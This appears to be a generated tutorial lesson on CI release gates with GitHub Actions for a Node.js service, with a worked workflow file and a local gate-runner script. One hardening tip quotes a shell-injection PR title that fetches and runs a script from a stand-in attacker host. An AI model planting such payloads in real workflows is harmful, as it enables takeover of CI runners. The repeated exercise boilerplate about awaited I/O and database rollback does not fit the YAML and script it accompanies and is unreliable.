## Prerequisites and Learning Objectives

::::visualization{id="trace-rolling-deploy" kind="production" title="A gated rolling deployment and graceful drain"}
::::

This lesson builds directly on [Containers, Docker Layers, Multi-Stage Builds, and Container Networking](/lesson/containers-docker-multistage), [OpenAPI 3.1 Specifications, Contract Testing, and API Evolution](/lesson/openapi-contracts), and [Failure Reproduction, Chaos Scenarios, and Reliability Testing](/lesson/failure-reproduction-reliability-testing).

A test suite that only runs when an engineer remembers to type `npm test` before pushing is not a safety net—it is a wish. Under deadline pressure, someone skips tests, merges a subtle TypeScript mismatch or broken SQL migration, and discovers it only when production fails. **Continuous Integration (CI)** turns engineering standards into automated, non-negotiable **release gates** enforced on every single pull request.

By the end of this lesson, you will be able to:

- Distinguish **Continuous Integration (CI)**, **Continuous Delivery**, and **Continuous Deployment (CD)** and choose the right boundary for a backend team.
- Design a complete **release gate ladder** for a backend service: static checks, unit tests, real-service integration tests (PostgreSQL, Redis, S3), migration replay, OpenAPI contract checks, security auditing, and container smoke tests.
- Guarantee **deterministic builds** using `npm ci`, locked dependency trees, and pinned base image digests.
- Author secure **GitHub Actions** workflows with least-privilege `permissions` (`contents: read`), service containers, job parallelism, caching, and pinned action versions.
- Apply the **Build Once, Promote Many** principle using immutable container artifacts rather than rebuilding differently for staging and production.

---

## The Engineering Problem: Why Manual Checks Break Down at Team Scale

Imagine three engineers working on DocuFlow simultaneously:

- Engineer A adds a column in `007_document_tags.sql` and tests against their local PostgreSQL database, which still has an extra column they added manually last week.
- Engineer B edits a response DTO in `documents.service.ts` without updating `openapi.json`.
- Engineer C bumps a package in `package.json` without updating `package-lock.json` and forgets to test the `Dockerfile` build.

Individually, each change seemed fine on its author's laptop. Combined on `main`, migrations fail on a clean database, client SDKs break against the OpenAPI contract, and the production Docker build crashes.

**Continuous Integration** eliminates "works on my machine" drift by running every change inside a **fresh, ephemeral, clean-room runner** on every commit and pull request—before code is allowed to merge into `main`.

---

## CI vs. Continuous Delivery vs. Continuous Deployment

These three terms are frequently conflated, yet they represent distinct levels of release automation:

```mermaid
flowchart LR
    PR["Push / Pull Request"] --> CI["Continuous Integration (Lint, Typecheck, Build, Real-Service Tests, Audit, Image Build)"]
    CI -->|"Passes all gates + Merge to main"| ART["Immutable Artifact Published (ghcr.io/org/docuflow:sha-9f4c2a1)"]
    ART --> STG["Auto-Deploy to Staging + Smoke Tests"]
    STG -->|"Manual Approval Gate (Continuous Delivery)"| PROD1["Deploy to Production"]
    STG -->|"Automated Canary Rollout (Continuous Deployment)"| PROD2["Deploy to Production"]
```

- **Continuous Integration (CI)**: Automatically builds and tests every commit and pull request against a clean environment, blocking merges whenever any gate fails.
- **Continuous Delivery**: Extends CI so that every commit on `main` produces a verified, deployable immutable artifact (such as a tagged Docker image) and automatically deploys it to staging—keeping `main` *always* ready to release to production with a single human approval click.
- **Continuous Deployment**: Removes the manual production approval gate; every commit passing all automated checks and staging/canary health probes rolls out automatically to production.

For most backend teams building stateful services like DocuFlow, **CI + Continuous Delivery** (automatic staging deploys, deliberate or scheduled production promotion with automated rollback checks) is the high-leverage sweet spot before investing in full canary automation.

---

## Designing the Release Gate Ladder

A well-designed CI pipeline orders checks from **fastest and cheapest** (seconds) to **heaviest and most thorough** (minutes), failing fast so engineers get feedback quickly without burning runner minutes on code that does not even compile.

| Gate Stage | What It Verifies | Typical Runtime | Bugs It Catches |
| :--- | :--- | :--- | :--- |
| **1. Deterministic Install** | `npm ci` against `package-lock.json` | 10–25s (cached) | Missing lockfile updates, drifted transitive packages |
| **2. Static Analysis & Types** | `tsc --noEmit`, ESLint / Prettier | 5–15s | Type errors, unused imports, unsafe `any` leaks, broken `.js` ESM imports |
| **3. Dependency Security Audit** | `npm audit --omit=dev --audit-level=high` | 5s | Known high/critical CVEs in production runtime dependencies |
| **4. Migration Clean Replay** | Run `node migrate.mjs` from scratch on an empty PostgreSQL 17 DB, then run it a *second* time to verify idempotency | 5s | Broken SQL syntax, missing `IF NOT EXISTS`, non-idempotent migrations |
| **5. Integration & Security Suite** | Run Vitest + Supertest against real PostgreSQL 17, Redis 7, and Moto S3 | 20–60s | SQL query bugs, tenant isolation regressions, race conditions, Redis fail-open defects, OpenAPI schema drift |
| **6. Production Container Build** | `docker build` using the exact production multi-stage `Dockerfile` | 20–45s | Missing files in `COPY`, broken `npm prune --omit=dev`, wrong `WORKDIR` or permissions |
| **7. Container Health Smoke Test** | Boot the newly built container against Compose services and assert `GET /health/ready` returns `200` | 10–15s | Runtime crashes when `devDependencies` are stripped, missing `ENV` defaults, broken `CMD` entrypoint |

Notice Gate 7: **never ship a Docker image that you built without starting it and hitting `/health/ready`!** One of the most common production outages happens when TypeScript tests pass using `devDependencies` (like `tsx` or `@types/*` or a misfiled package in `devDependencies` instead of `dependencies`), the Docker image builds cleanly, and then the container crashes on startup in production with `ERR_MODULE_NOT_FOUND` because `npm prune --omit=dev` removed the misclassified package. A 10-second container smoke test catches this 100% of the time in CI.

---

## Deterministic Builds: Locking Every Moving Part

If you rebuild commit `9f4c2a1` today and again three weeks from now, both builds should produce the same behavior. Three rules guarantee determinism:

1. **Always use `npm ci`, never `npm install` in CI or Docker**:
   - `npm ci` deletes any existing `node_modules` and installs exact versions strictly from `package-lock.json`.
   - If `package.json` and `package-lock.json` are out of sync, `npm ci` fails loudly instead of silently rewriting the lockfile.
2. **Pin runtime and service versions**:
   - Specify `node-version: '24'` (or `.nvmrc`), `postgres:17-alpine`, `redis:7-alpine`, and `motoserver/moto:5.1.15`.
   - For high-security environments, pin base images by immutable digest: `FROM node:24-bookworm-slim@sha256:...`.
3. **Build Once, Promote Many (Immutable Artifacts)**:
   - Never run `docker build` separately on your staging server and again on your production server (two builds separated by hours can pull different OS security patches or npm registry changes).
   - Instead, CI builds **one** image tagged with the exact Git commit SHA (`ghcr.io/yourorg/docuflow:sha-9f4c2a1`), tests *that exact image*, pushes it to a container registry (or uploads a build artifact), and deploys that identical image digest to staging and then production—changing **only** runtime environment configuration!

---

## GitHub Actions Architecture and Security Hardening

GitHub Actions executes YAML workflows located under `.github/workflows/*.yml`. Every workflow is composed of four building blocks:

- **Triggers (`on`)**: Events such as `push` (to `main`), `pull_request`, or `workflow_dispatch` (manual trigger).
- **Jobs**: Independent virtual machine runners (`ubuntu-latest`) that run in parallel by default unless linked with `needs: [other-job]`.
- **Steps**: Sequential commands (`run:`) or reusable actions (`uses:`) executing inside a job's runner.
- **Services**: Auxiliary Docker containers (PostgreSQL, Redis) started alongside a job—or you can boot your repository's own `compose.yaml` directly via `docker compose up -d --wait` so CI tests the exact same Compose stack developers run locally!

### Essential GitHub Actions Security Rules

A CI pipeline holds powerful credentials (registry push tokens, deployment keys). Harden every workflow from day one:

1. **Explicit least-privilege `permissions:`**: Set `permissions: { contents: read }` at the top of the workflow so the automatic `GITHUB_TOKEN` is read-only by default. Grant elevated permissions (like `packages: write`) **only** on the specific publish job that runs on `main` (never on untrusted fork PRs!).
2. **Concurrency cancellation**: Cancel obsolete runs when an engineer pushes a new commit to the same PR branch so stale builds do not waste runner capacity:
   ```yaml
   concurrency:
     group: ci-${{ github.workflow }}-${{ github.ref }}
     cancel-in-progress: true
   ```
3. **Never interpolate untrusted PR titles or branch names directly inside `run:` shell commands**: An attacker opening a PR titled `$(curl attacker.example | sh)` can achieve shell injection if you write `run: echo "${{ github.event.pull_request.title }}"`. Always pass dynamic GitHub contexts via `env:` variables instead.
4. **Never print secrets**: GitHub masks configured `${{ secrets.* }}` values in logs, but encoding them (base64, JSON escaping) can bypass masking. Never dump `env` or `process.env` in CI logs.
5. **Job timeouts**: Always set `timeout-minutes: 15` so a hung test or stalled socket cannot burn 6 hours of CI quota.

---

## Worked Example: Production-Grade CI Workflow

Below is a clean two-job GitHub Actions workflow separating fast static checks from real-service integration tests and container smoke verification:

**Build `.github/workflows/ci.yml` in order.** Modify the named file at the section indicated by its existing declarations. Every snippet is partial. Append each part to the previous one and preserve open scopes and indentation. Keep existing imports and add only those required by the first part. Do not run an incomplete file. After the final part, run the verification command shown in the surrounding lesson.

**Part 1 of 4 · .github/workflows/ci.yml.** Add this immediately after the preceding part in `.github/workflows/ci.yml`. This unit establishes the file boundary and its initial dependencies. Keep all earlier declarations. The next unit relies on the names introduced here.

```yaml part=guided-cicd-github-actions-gates-0116
# .github/workflows/ci.yml
name: CI Release Gates

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true

jobs:
  static-checks:
    name: Typecheck, Lint, and Security Audit
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-node@v4
        with:
          node-version: '24'
          cache: 'npm'

      - name: Install locked dependencies
        run: npm ci

```

**Check this part.** group: ci-${{ github.ref }} name: Typecheck, Lint, and Security Audit Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::exercise{id="guided-cicd-github-actions-gates-0116-practice-1" type="testing-challenge" title="Verify the failure boundary in ci.yml"}
**Your task.** Trace one success and one failure through the unit you just added to `.github/workflows/ci.yml`. Identify which state can change before the response is sent, then add a focused assertion for the invariant that must still hold if the next I/O operation rejects.

**Constraints.** Use the lesson’s existing test framework. Keep the fixture isolated. Do not invoke external services or change public behavior to make the assertion pass.

**Acceptance criteria.** The test fails when the cleanup or invariant check is removed, passes after it is restored, and closes any handle it opens.

:::hint{title="Follow the awaited operation"}
Find the first awaited operation in the unit. Make its test double reject after acquisition or before commit, then inspect the cleanup branch.
:::

:::hint{title="Assert state as well as status"}
Query or inspect the fixture after the failure. A response code alone cannot prove that a row or resource was cleaned up.
:::

:::solution
Write the failure test around the existing operation, return a rejected promise from its injected dependency, then assert the domain or HTTP failure expected by the surrounding lesson. In a finally block, close the application or connection. Afterward query the isolated fixture and assert that the uncommitted row is absent or the acquired resource has been released. This solution intentionally leaves the exact method and fixture names to the test framework already introduced in this lesson.

**Why this works.** It proves the postcondition after failure and leaves production behavior unchanged. A mock-only test can prove control flow, while an integration test is needed to prove database rollback or pool cleanup.

**Verification.** Remove the cleanup or rollback temporarily and run only this test. Confirm it fails, restore the code, then run the lesson’s complete test command.
:::
::::

**Part 2 of 4 · - name: TypeScript typecheck.** Add this immediately after the preceding part in `.github/workflows/ci.yml`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```yaml part=guided-cicd-github-actions-gates-0116
      - name: TypeScript typecheck
        run: npx tsc --noEmit

      - name: Production dependency audit
        run: npm audit --omit=dev --audit-level=high

  integration-and-container:
    name: Migrations, Integration Tests, and Container Smoke
    needs: [static-checks]
    runs-on: ubuntu-latest
    timeout-minutes: 15
    env:
      DATABASE_URL: postgres://postgres:localonly@127.0.0.1:56432/docuflow
      REDIS_URL: redis://127.0.0.1:56379
      S3_ENDPOINT: http://127.0.0.1:59000
      S3_BUCKET: docuflow-local
      AWS_REGION: us-east-1
      AWS_ACCESS_KEY_ID: local
      AWS_SECRET_ACCESS_KEY: local
    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-node@v4
        with:
          node-version: '24'
          cache: 'npm'

      - name: Install locked dependencies
        run: npm ci

```

**Check this part.** - name: TypeScript typecheck - name: Production dependency audit Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

**Part 3 of 4 · - name: Start PostgreSQL, Redis, and Moto S3.** Add this immediately after the preceding part in `.github/workflows/ci.yml`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```yaml part=guided-cicd-github-actions-gates-0116
      - name: Start PostgreSQL, Redis, and Moto S3
        run: docker compose up -d --wait

      - name: Run migrations twice (clean apply + idempotency check)
        run: |
          node migrate.mjs
          node migrate.mjs

      - name: Run full test suite
        run: npm test

      - name: Build production Docker image
        run: docker build -t "docuflow:sha-${GITHUB_SHA::7}" .

      - name: Smoke test compiled container image
        run: |
          docker run -d --name docuflow-smoke \
            --network host \
            -e NODE_ENV=production \
            -e PORT=3000 \
            -e DATABASE_URL="$DATABASE_URL" \
            -e REDIS_URL="$REDIS_URL" \
            -e S3_ENDPOINT="$S3_ENDPOINT" \
            -e S3_BUCKET="$S3_BUCKET" \
            -e AWS_REGION="$AWS_REGION" \
            -e AWS_ACCESS_KEY_ID="$AWS_ACCESS_KEY_ID" \
            -e AWS_SECRET_ACCESS_KEY="$AWS_SECRET_ACCESS_KEY" \
            "docuflow:sha-${GITHUB_SHA::7}"

```

**Check this part.** - name: Start PostgreSQL, Redis, and Moto S3 run: docker compose up -d --wait Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

**Part 4 of 4 · for i in $(seq 1 20); do.** Add this immediately after the preceding part in `.github/workflows/ci.yml`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```yaml part=guided-cicd-github-actions-gates-0116
          for i in $(seq 1 20); do
            if curl -fsS http://127.0.0.1:3000/health/ready; then
              echo ""
              echo "Container smoke test passed!"
              exit 0
            fi
            sleep 1
          done
          docker logs docuflow-smoke
          exit 1

      - name: Cleanup smoke container and services
        if: always()
        run: |
          docker rm -f docuflow-smoke || true
          docker compose down -v
```

**Check this part.** if curl -fsS http://127.0.0.1:3000/health/ready; then echo "Container smoke test passed!" Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::complete-implementation{id="guided-cicd-github-actions-gates-0116" file=".github/workflows/ci.yml" title="Complete ci.yml reference" assembled="true"}
The following reference is assembled from the ordered parts above. Compare it after completing the lesson’s verification step.

```yaml
# .github/workflows/ci.yml
name: CI Release Gates

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true

jobs:
  static-checks:
    name: Typecheck, Lint, and Security Audit
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-node@v4
        with:
          node-version: '24'
          cache: 'npm'

      - name: Install locked dependencies
        run: npm ci

      - name: TypeScript typecheck
        run: npx tsc --noEmit

      - name: Production dependency audit
        run: npm audit --omit=dev --audit-level=high

  integration-and-container:
    name: Migrations, Integration Tests, and Container Smoke
    needs: [static-checks]
    runs-on: ubuntu-latest
    timeout-minutes: 15
    env:
      DATABASE_URL: postgres://postgres:localonly@127.0.0.1:56432/docuflow
      REDIS_URL: redis://127.0.0.1:56379
      S3_ENDPOINT: http://127.0.0.1:59000
      S3_BUCKET: docuflow-local
      AWS_REGION: us-east-1
      AWS_ACCESS_KEY_ID: local
      AWS_SECRET_ACCESS_KEY: local
    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-node@v4
        with:
          node-version: '24'
          cache: 'npm'

      - name: Install locked dependencies
        run: npm ci

      - name: Start PostgreSQL, Redis, and Moto S3
        run: docker compose up -d --wait

      - name: Run migrations twice (clean apply + idempotency check)
        run: |
          node migrate.mjs
          node migrate.mjs

      - name: Run full test suite
        run: npm test

      - name: Build production Docker image
        run: docker build -t "docuflow:sha-${GITHUB_SHA::7}" .

      - name: Smoke test compiled container image
        run: |
          docker run -d --name docuflow-smoke \
            --network host \
            -e NODE_ENV=production \
            -e PORT=3000 \
            -e DATABASE_URL="$DATABASE_URL" \
            -e REDIS_URL="$REDIS_URL" \
            -e S3_ENDPOINT="$S3_ENDPOINT" \
            -e S3_BUCKET="$S3_BUCKET" \
            -e AWS_REGION="$AWS_REGION" \
            -e AWS_ACCESS_KEY_ID="$AWS_ACCESS_KEY_ID" \
            -e AWS_SECRET_ACCESS_KEY="$AWS_SECRET_ACCESS_KEY" \
            "docuflow:sha-${GITHUB_SHA::7}"

          for i in $(seq 1 20); do
            if curl -fsS http://127.0.0.1:3000/health/ready; then
              echo ""
              echo "Container smoke test passed!"
              exit 0
            fi
            sleep 1
          done
          docker logs docuflow-smoke
          exit 1

      - name: Cleanup smoke container and services
        if: always()
        run: |
          docker rm -f docuflow-smoke || true
          docker compose down -v
```
::::
---

## Executable Local Experiment: Local CI Gate Runner Script

You should never have to push 8 "fix CI" commits to GitHub just to see if your pipeline passes. Let's build a standalone Node.js CI gate runner script that mirrors the exact clean-room verification stages locally—and fails with a non-zero exit code at the first broken gate.

- **Filename**: `scripts/local-ci-gate.mjs`
- **Dependencies**: Node.js 24 built-ins only (`node:child_process`, `node:fs`)
- **Command**: `node scripts/local-ci-gate.mjs`

**Build `scripts/local-ci-gate.mjs` in order.** Modify the named file at the section indicated by its existing declarations. Every snippet is partial. Append each part to the previous one and preserve open scopes and indentation. Keep existing imports and add only those required by the first part. Do not run an incomplete file. After the final part, run the verification command shown in the surrounding lesson.

**Part 1 of 2 · scripts/local-ci-gate.mjs.** Add this immediately after the preceding part in `scripts/local-ci-gate.mjs`. This unit establishes the file boundary and its initial dependencies. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-cicd-github-actions-gates-0235
// scripts/local-ci-gate.mjs
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import process from 'node:process';

const gates = [
  {
    name: 'Verify lockfile exists',
    check: () => {
      if (!fs.existsSync('package-lock.json')) {
        throw new Error('Missing package-lock.json; deterministic npm ci requires a lockfile');
      }
    },
  },
  {
    name: 'Verify Node.js 24 runtime',
    check: () => {
      const major = Number(process.versions.node.split('.')[0]);
      if (major < 24) {
        throw new Error(`Expected Node.js 24+, found ${process.versions.node}`);
      }
    },
  },
  {
    name: 'Verify no plaintext .env tracked in git',
    cmd: 'git',
    args: ['ls-files', '--error-unmatch', '.env'],
    expectFailure: true,
    failureMessage: '.env is tracked by Git! Remove it with git rm --cached .env and rotate secrets.',
  },
];
```

**Check this part.** scripts/local-ci-gate.mjs import { spawnSync } from 'node:child_process'; Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::exercise{id="guided-cicd-github-actions-gates-0235-practice-1" type="testing-challenge" title="Verify the failure boundary in local-ci-gate.mjs"}
**Your task.** Trace one success and one failure through the unit you just added to `scripts/local-ci-gate.mjs`. Identify which state can change before the response is sent, then add a focused assertion for the invariant that must still hold if the next I/O operation rejects.

**Constraints.** Use the lesson’s existing test framework. Keep the fixture isolated. Do not invoke external services or change public behavior to make the assertion pass.

**Acceptance criteria.** The test fails when the cleanup or invariant check is removed, passes after it is restored, and closes any handle it opens.

:::hint{title="Follow the awaited operation"}
Find the first awaited operation in the unit. Make its test double reject after acquisition or before commit, then inspect the cleanup branch.
:::

:::hint{title="Assert state as well as status"}
Query or inspect the fixture after the failure. A response code alone cannot prove that a row or resource was cleaned up.
:::

:::solution
Write the failure test around the existing operation, return a rejected promise from its injected dependency, then assert the domain or HTTP failure expected by the surrounding lesson. In a finally block, close the application or connection. Afterward query the isolated fixture and assert that the uncommitted row is absent or the acquired resource has been released. This solution intentionally leaves the exact method and fixture names to the test framework already introduced in this lesson.

**Why this works.** It proves the postcondition after failure and leaves production behavior unchanged. A mock-only test can prove control flow, while an integration test is needed to prove database rollback or pool cleanup.

**Verification.** Remove the cleanup or rollback temporarily and run only this test. Confirm it fails, restore the code, then run the lesson’s complete test command.
:::
::::

**Part 2 of 2 · let failed = false;.** Add this immediately after the preceding part in `scripts/local-ci-gate.mjs`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-cicd-github-actions-gates-0235

let failed = false;

for (const gate of gates) {
  const started = Date.now();
  try {
    if (gate.check) {
      gate.check();
    } else {
      const result = spawnSync(gate.cmd, gate.args, { encoding: 'utf8' });
      const succeeded = result.status === 0;
      if (gate.expectFailure && succeeded) {
        throw new Error(gate.failureMessage);
      }
      if (!gate.expectFailure && !succeeded) {
        throw new Error(result.stderr || `Command exited with status ${result.status}`);
      }
    }
    console.log(`[PASS] ${gate.name} (${Date.now() - started} ms)`);
  } catch (err) {
    failed = true;
    console.error(`[FAIL] ${gate.name}: ${err.message}`);
    break;
  }
}

process.exit(failed ? 1 : 0);
```

**Check this part.** for (const gate of gates) { const started = Date.now(); Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::complete-implementation{id="guided-cicd-github-actions-gates-0235" file="scripts/local-ci-gate.mjs" title="Complete local-ci-gate.mjs reference" assembled="true"}
The following reference is assembled from the ordered parts above. Compare it after completing the lesson’s verification step.

```js
// scripts/local-ci-gate.mjs
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import process from 'node:process';

const gates = [
  {
    name: 'Verify lockfile exists',
    check: () => {
      if (!fs.existsSync('package-lock.json')) {
        throw new Error('Missing package-lock.json; deterministic npm ci requires a lockfile');
      }
    },
  },
  {
    name: 'Verify Node.js 24 runtime',
    check: () => {
      const major = Number(process.versions.node.split('.')[0]);
      if (major < 24) {
        throw new Error(`Expected Node.js 24+, found ${process.versions.node}`);
      }
    },
  },
  {
    name: 'Verify no plaintext .env tracked in git',
    cmd: 'git',
    args: ['ls-files', '--error-unmatch', '.env'],
    expectFailure: true,
    failureMessage: '.env is tracked by Git! Remove it with git rm --cached .env and rotate secrets.',
  },
];

let failed = false;

for (const gate of gates) {
  const started = Date.now();
  try {
    if (gate.check) {
      gate.check();
    } else {
      const result = spawnSync(gate.cmd, gate.args, { encoding: 'utf8' });
      const succeeded = result.status === 0;
      if (gate.expectFailure && succeeded) {
        throw new Error(gate.failureMessage);
      }
      if (!gate.expectFailure && !succeeded) {
        throw new Error(result.stderr || `Command exited with status ${result.status}`);
      }
    }
    console.log(`[PASS] ${gate.name} (${Date.now() - started} ms)`);
  } catch (err) {
    failed = true;
    console.error(`[FAIL] ${gate.name}: ${err.message}`);
    break;
  }
}

process.exit(failed ? 1 : 0);
```
::::
### Expected Output (inside a clean Git project with Node 24 and `package-lock.json`)

```text
[PASS] Verify lockfile exists (0 ms)
[PASS] Verify Node.js 24 runtime (0 ms)
[PASS] Verify no plaintext .env tracked in git (6 ms)
```

Try creating an empty `.env` file and running `git add -N .env` (intent-to-add), then re-running `node scripts/local-ci-gate.mjs`: the gate immediately exits with code `1` and blocks the commit! (Clean up afterward with `git reset .env && rm .env`.)

---

## Common Mistakes and Production Failure Scenarios

| Mistake | What Happens | Remedy |
| :--- | :--- | :--- |
| Mocking PostgreSQL and Redis in CI tests | Unit tests pass while SQL syntax errors, missing indexes, and constraint violations reach production | Run integration tests against real ephemeral `postgres:17-alpine` and `redis:7-alpine` containers |
| Skipping `node migrate.mjs` twice in CI | A migration written without idempotency or referencing a manually created local table fails on fresh deploys | Replay all migrations from scratch on an empty DB, then re-run to verify idempotency |
| Running `npm audit` without `--omit=dev` | Low-impact CVEs in test/build tools break deploys unnecessarily while real runtime issues get ignored | Audit runtime dependencies strictly (`--omit=dev --audit-level=high`) and triage dev tools on a weekly schedule |
| Rebuilding Docker images separately in production | Production pulls a newly released broken sub-dependency that never ran through CI | Build once in CI, tag by Git SHA, verify via smoke test, and promote that exact image digest |
| Granting `permissions: write-all` on PR workflows | A malicious pull request could steal write tokens or push tampered packages | Always default to `permissions: { contents: read }` and scope write tokens strictly to protected `main` release jobs |

---

## Exercises and Knowledge Checks

1. **Branch Protection Design**: Suppose your repository has the two-job workflow above (`static-checks` and `integration-and-container`). Which GitHub branch protection rules on `main` prevent someone from bypassing CI and pushing a broken build?
2. **Idempotent Migration Gate**: Why did our workflow run `node migrate.mjs` **twice** in a row? What specific class of bug does the second invocation catch that the first invocation misses?
3. **Shell Injection Audit**: Look at this buggy GitHub Actions step:
   ```yaml
   - run: echo "Testing branch ${{ github.head_ref }}"
   ```
   Explain how a malicious contributor opening a PR from a crafted branch name could execute arbitrary commands on the runner, and rewrite the step safely using `env:`.
4. **Flaky Test Discipline**: One integration test fails 1 out of every 10 CI runs because it asserts a background worker finishes within `50ms`. Why is clicking "Re-run failed jobs" dangerous, and how should you fix the root cause (polling with timeout vs fixed `sleep`)?

---

## References and Further Reading

- [GitHub Actions Documentation](https://docs.github.com/en/actions)
- [GitHub Actions Security Hardening Guide](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [Node.js Best Practices — Production & CI](https://github.com/goldbergyoni/nodebestpractices)
- [Martin Fowler: Continuous Integration](https://martinfowler.com/articles/continuousIntegration.html)
